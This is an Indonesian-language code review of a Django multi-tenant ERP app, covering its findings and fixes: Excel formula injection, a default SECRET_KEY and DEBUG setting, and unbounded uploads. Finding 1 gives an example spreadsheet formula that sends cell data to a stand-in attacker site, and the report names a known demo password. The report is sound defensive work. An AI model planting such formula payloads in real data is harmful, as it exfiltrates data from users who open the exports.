# Cek Keamanan ERP GACOR

Tanggal: 18 Desember 2026
Jenis: review terfokus dengan membaca kode sumber (bukan audit penuh, bukan uji penetrasi).
Cakupan: `apps/`, `config/`, `templates/`. Tidak diuji: server produksi, konfigurasi proxy/hosting, dan celah keamanan di library pihak ketiga (versi di `requirements.txt` belum dicocokkan dengan database CVE).

## Ringkasan

| No | Temuan | Status | Prioritas |
| --- | --- | --- | --- |
| 1 | Ekspor Excel segmentasi bisa berisi formula berbahaya (formula injection) | **Sudah diperbaiki** | Sedang |
| 2 | `SECRET_KEY` punya nilai cadangan yang diketahui umum dan `DEBUG` menyala secara bawaan | **Sudah diperbaiki** | - |
| 3 | Unggahan impor tanpa batas ukuran, file yang ditolak tetap tersimpan di disk | **Sudah diperbaiki** | Rendah |
| 4 | Nomor faktur bisa kembar saat dua faktur diposting bersamaan (PostgreSQL) | Bug integritas data, bukan celah akses | - |
| 5 | `seed_demo` berbahaya bila dijalankan di server produksi | Risiko operasional | - |
| 6 | Tabel `AuditLog` ada tetapi tidak pernah diisi | Kekurangan jejak audit | - |

### Perbaikan (18 Desember 2026)

| Temuan | Perubahan | Tes penjaga |
| --- | --- | --- |
| 1 | Fungsi `_force_text()` di `apps/analytics/views.py` memaksa setiap sel teks bertipe teks (`data_type = "s"`) | `SegmentationTests.test_export_writes_formula_like_names_as_text` |
| 2 | `config/settings.py`: `DEBUG` bawaan `False`. Tanpa `SECRET_KEY` di production, aplikasi berhenti dengan `ImproperlyConfigured`. Ditambahkan `.env.example` | `ProductionSettingsTests` (2 tes) |
| 3 | `UploadForm.clean_file()` menolak file > 10 MB sebelum disimpan. File yang gagal dibaca ikut dihapus dari disk | `test_file_over_size_limit_is_rejected_before_saving`, `test_unreadable_file_is_removed_from_disk` |

Penjelasan rinci tiap temuan di bawah ini tetap disimpan sebagai catatan.

## Kontrol yang sudah benar

Bagian ini sudah diperiksa dan tidak ditemukan masalah:

- **Pemisahan data antar perusahaan.** Setiap view mengambil data lewat `for_company(request.company)`: `_invoice()` di sales, `_job()` di imports, `_runs()` di analytics, `_entity()` + `for_company` di master, serta query di inventory dan accounting. Membuka ID milik perusahaan lain menghasilkan 404.
- **Dropdown di form ikut dibatasi.** `TenantModelForm`, `LineForm`, dan `OpeningStockForm` memfilter pilihan produk, pelanggan, dan gudang ke perusahaan aktif. Mengirim ID produk perusahaan lain lewat POST ditolak sebagai pilihan tidak valid.
- **Perusahaan aktif tidak bisa dipalsukan.** `CurrentCompanyMiddleware` selalu mencocokkan ID di session dengan `Membership` milik pengguna. Ini sudah ada tesnya: `test_forged_session_company_is_ignored`.
- **Hak akses per peran.** `@role_required` dipasang di semua view yang mengubah data. Matriks perannya diuji di `RoleAccessTests`.
- **CSRF.** Semua form POST memakai `{% csrf_token %}`. Request HTMX membawa header `X-CSRFToken` dari `base.html`.
- **XSS.** Template memakai autoescape bawaan Django. Satu-satunya `|safe` ada di `templates/_form_fields.html:6` untuk `help_text`, dan semua `help_text` ditulis developer di kode, bukan diisi pengguna. Aturannya: jangan pernah mengisi `help_text` dari data pengguna.
- **Impor tidak bisa menimpa data perusahaan lain.** `save_row()` memakai `update_or_create(company=company, ...)`.
- **Transaksi uang dan stok.** `post_invoice` dan `receive_payment` mengunci baris faktur (`select_for_update`). Pembayaran ditolak kalau nilainya 0 atau lebih dari sisa tagihan.
- **File unggahan tidak disajikan publik.** `MEDIA_ROOT` tidak dipasang di `config/urls.py`, jadi file impor tidak bisa diunduh lewat URL.

## Temuan 1: Formula injection di ekspor Excel segmentasi

**Lokasi:** `apps/analytics/views.py:87`, fungsi `export_segments`.

**Masalah:** kolom nama, telepon, dan kota pelanggan ditulis apa adanya ke file Excel. Library `openpyxl` menganggap teks yang diawali `=` sebagai **formula**. Ini sudah dicek langsung:

```
ws.append(['=HYPERLINK("http://x","klik")'])  ->  data_type 'f' (formula)
```

**Skenario:**

1. Pengguna berperan **Admin** (tidak punya akses Analitik) mengisi nama pelanggan `=HYPERLINK("http://situs-penyerang/?d="&B5,"Klik di sini")`. Nama itu bisa diisi di Master data atau lewat impor Excel.
2. Manajer, Finance, atau Owner mengekspor segmen lalu membuka filenya di Excel.
3. Sel itu tampil sebagai tautan. Kalau diklik, data dari sel lain terkirim ke penyerang. Formula lain bisa menampilkan isi yang menipu.

**Perbaikan terkecil:** paksa semua teks dari pengguna disimpan sebagai teks, bukan formula.

```python
# apps/analytics/views.py, di dalam loop ekspor
ws.append([...])
for cell in ws[ws.max_row]:
    if isinstance(cell.value, str):
        cell.data_type = "s"
```

Tambahkan tes: pelanggan bernama `=1+1` diekspor, lalu `data_type` sel nama harus `"s"`.

## Temuan 2: SECRET_KEY dan DEBUG bawaan

**Lokasi:** `config/settings.py:21-22`.

```python
SECRET_KEY = os.environ.get("SECRET_KEY", "dev-only-ganti-di-production")
DEBUG = env_bool("DEBUG", True)
```

**Masalah:** kalau aplikasi dijalankan di server tanpa variabel `SECRET_KEY` dan `DEBUG`:

- `DEBUG` menyala, sehingga halaman error menampilkan potongan kode dan pengaturan.
- `SECRET_KEY` memakai nilai yang tertulis di kode. Siapa pun yang membaca kode bisa memalsukan tanda tangan session, cookie, dan token reset password.

Di laptop, `.env` sudah berisi `SECRET_KEY`, jadi ini hanya berisiko di server. Statusnya **perlu dicek di server**: apakah variabel itu benar-benar diisi.

**Perbaikan terkecil:** gagal saat start kalau server produksi tidak diberi kunci.

```python
from django.core.exceptions import ImproperlyConfigured

DEBUG = env_bool("DEBUG", False)
SECRET_KEY = os.environ.get("SECRET_KEY", "")
if not SECRET_KEY:
    if not DEBUG:
        raise ImproperlyConfigured("SECRET_KEY wajib diisi di production.")
    SECRET_KEY = "dev-only-ganti-di-production"
```

Setelah diubah, `.env` di laptop harus berisi `DEBUG=true` (sekarang sudah begitu).

## Temuan 3: Unggahan impor tanpa batas ukuran

**Lokasi:** `apps/imports/views.py:31-35`.

**Masalah:**

- Tidak ada batas ukuran file. Pengguna berperan Owner, Admin, atau Finance bisa mengunggah file sangat besar sampai disk penuh. Batas 50.000 baris baru dicek **setelah** seluruh file dibaca pandas ke memori.
- Kalau file ditolak, `job.delete()` hanya menghapus baris database. File fisiknya tetap ada di `media/imports/`.

**Perbaikan terkecil:**

```python
# di UploadForm
MAX_UPLOAD = 10 * 1024 * 1024  # 10 MB

def clean_file(self):
    f = self.cleaned_data["file"]
    if f.size > MAX_UPLOAD:
        raise forms.ValidationError("Ukuran file maksimal 10 MB.")
    return f

# di view, saat file ditolak
job.file.delete(save=False)
job.delete()
```

## Catatan lain (bukan celah akses)

**4. Nomor faktur bisa kembar.** `_next_number()` (`apps/sales/services.py:24`) membaca nomor terakhir tanpa kunci, dan kolom `number` tidak punya constraint unik. Di PostgreSQL, dua faktur berbeda yang diposting di detik yang sama bisa mendapat nomor yang sama. Di SQLite tidak terjadi karena SQLite menulis satu per satu. Perbaikan: kunci baris `Company` (`select_for_update`) sebelum `_next_number`, seperti yang sudah dilakukan `post_journal`. Tambahkan juga `UniqueConstraint(fields=["company", "number"], condition=~Q(number=""))`.

**5. `seed_demo` di server produksi.**
- Perintah ini membuat user `owner`, `manajer`, `finance`, dan `admin` dengan password `demo12345` yang diketahui umum.
- Pendaftaran perusahaan terbuka untuk siapa saja. Kalau pelanggan sungguhan menamai perusahaannya "Toko Contoh", `seed_demo --reset` akan menghapus semua data mereka.
- Saran: perintah ini menolak jalan kalau `DEBUG` mati.

**6. `AuditLog` tidak pernah diisi.** Docstring-nya menyebut tabel ini "diisi oleh service layer", tetapi tidak ada kode yang menulis ke sana. Akibatnya tidak ada jejak siapa yang memposting faktur atau mencatat pembayaran, selain kolom `created_by`.

**Penguatan yang disarankan sebelum online:**
- Batasi percobaan login (misalnya dengan `django-axes`).
- Pasang `SECURE_HSTS_SECONDS`.
- Cek versi library dengan `pip-audit`.
